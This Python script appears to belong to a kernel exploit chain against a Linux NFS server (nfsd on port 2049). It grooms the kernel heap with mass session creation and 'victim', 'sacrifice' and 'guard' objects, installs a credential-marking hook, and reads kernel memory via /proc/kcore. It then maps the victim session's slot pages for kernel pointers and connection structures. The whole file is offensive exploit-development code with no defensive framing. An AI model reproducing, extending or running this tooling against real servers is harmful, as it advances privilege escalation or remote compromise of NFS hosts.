#!/usr/bin/env python3
"""g64_quick -- one victim, dump slot page + page+1 class from kcore.

Usage: sudo -n TF_KC=1 BOOT_ID=q1 python3 g64_quick.py 10.0.3.50 2049 [NPRESESS]
"""
import os
import struct
import sys
import time

os.environ.setdefault("TF_KC", "1")
HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2] if len(sys.argv) > 2 else 2049)
NPS = int(sys.argv[3]) if len(sys.argv) > 3 else 0
BOOT_ID = os.environ.get("BOOT_ID", "q%d" % int(time.time()))
JSONL = os.environ.get("TF_LIVE_JSONL", "/tmp/%s.jsonl" % BOOT_ID)
os.environ["TF_LIVE_JSONL"] = JSONL
os.environ["BOOT_ID"] = BOOT_ID
sys.argv = ["g64q", HOST, str(PORT), "probe"]

H = None


def load():
    global H
    import tf2_s1_harness as _H
    H = _H
    return H


def q(m, o):
    return struct.unpack_from("<Q", m, o)[0]


def classify(mem, tag):
    lo, hi = 0xFFFFFFFF80000000, 0xFFFFFFFFC0000000
    words = [q(mem, i) for i in range(0, 0x1000 - 8, 8)]
    txt = [w for w in words if lo <= w < hi]
    mod = [w for w in words if 0xFFFFFFFFC0000000 <= w < 0xFFFFFFFFD0000000]
    canon = [w for w in words if H.KCX.canon(w)]
    print("[%s] nonzero=%d text=%d mod=%d canon8=%d" % (
        tag, sum(1 for b in mem if b), len(txt), len(mod), len(canon)))
    print("  q0..7:", " ".join("%#x" % w for w in words[:8]))
    # conn-shaped chunks (64-stride)
    nconn = 0
    for o in range(0, 0x1000 - 0x40 + 1, 8):
        c = H.C2.is_conn(mem, o)
        if c:
            nconn += 1
            print("  conn@%#x cb=%#x xp=%#x ses=%#x pers_ok=%s singleton=%s"
                  % (o, c["cb"], c["xp"], c["ses"], c["pers_ok"],
                     c["singleton"]))
            if nconn > 8:
                break
    print("  conn-shaped at 8-step:", nconn)
    # canonical qwords that point at a live conn
    hits = []
    for i, w in enumerate(words):
        if not H.KCX.canon(w):
            continue
        try:
            raw = H.KCX.read(w, 0x40)
        except ValueError:
            continue
        c = H.C2.is_conn(raw, 0)
        if c:
            hits.append((i * 8, w, c))
    print("  qwords pointing at a live conn: %d" % len(hits))
    for off, w, c in hits[:12]:
        print("    +%#04x -> conn %#x xp=%#x ses=%#x pers_ok=%s"
              % (off, w, c["xp"], c["ses"], c["pers_ok"]))
    return dict(text=len(txt), mod=len(mod), conn_chunks=nconn,
                conn_ptrs=[(o, w) for o, w, _ in hits])


def main():
    load()
    Z, C2, KCX = H.Z, H.C2, H.KCX
    print("KCX.on=%s PAGE_OFF=%#x" % (KCX.on, H.PAGE_OFF or 0))
    p = Z.make_params(HOST, PORT, victim_slots=42, vehicle_slots=42,
                      nfsd_threads=256, temp_conn_cap=20,
                      maxresp_cached=Z.MAXRESP_CACHED, min_pairs=8,
                      discovery_marks=48)
    ch = H.TF2Chain(p, log=H.log, fill=int(os.environ.get("FILL", "512")),
                    sacrifice=H.SAC, guard=H.GUARD)
    H.install_mark_cred(ch)
    ch.p0()
    t0 = time.time()
    ch.fill96(why="g64 quick")
    print("fill96 done in %.1fs" % (time.time() - t0))
    pres = []
    for i in range(NPS):
        sid, c, r = ch.cn.create_session(Z.MAXRESP_CACHED, 42, "pre%02d" % i)
        pres.append(sid)
    sid, cached, reqs = ch.new_slot_session(Z.MAXRESP_CACHED, 42, "victim")
    print("victim sid=%s cached=%d maxreqs=%d" % (sid.hex(), cached, reqs))
    sl = KCX.sess(sid)
    print("session @ %s" % (None if sl is None else hex(sl)))
    if sl is None:
        return 1
    slots = [KCX.q(sl + 176 + 8 * i) for i in range(42)]
    page = slots[0] & ~0xFFF
    print("slot0=%#x page=%#x" % (slots[0], page))
    print("slot page:", KCX.page(page))
    for d in (0, 1, 2, -1):
        pg = page + 0x1000 * d
        try:
            mem = KCX.read(pg, 0x1000)
        except ValueError:
            print("page%+d %#x unmapped" % (d, pg))
            continue
        print("page%+d %#x inuse/obj=%s" % (d, pg, KCX.page(pg)))
        classify(mem, "p%+d" % d)
        if d == 1:
            with open("/tmp/g64_page1.bin", "wb") as fh:
                fh.write(mem)
            n = mem.find(sid)
            print("  victim sid bytes at +%s" % (None if n < 0 else hex(n)))
    # find a conn of the victim: bind one, then look at page+1 again
    try:
        made = ch.bind_conns(sid, 2)
        print("bound conns: %d" % made)
        mem = KCX.read(page + 0x1000, 0x1000)
        classify(mem, "p+1 after bind")
        # read the victim session struct fields
        print("session qwords:")
        raw = KCX.read(sl, 0x100)
        for o in range(0, 0x100, 8):
            print("  +%#04x %#x" % (o, q(raw, o)))
    except Exception as exc:  # noqa: BLE001
        print("bind failed: %r" % (exc,))
    print("jsonl", JSONL)
    return 0


if __name__ == "__main__":
    sys.exit(main())
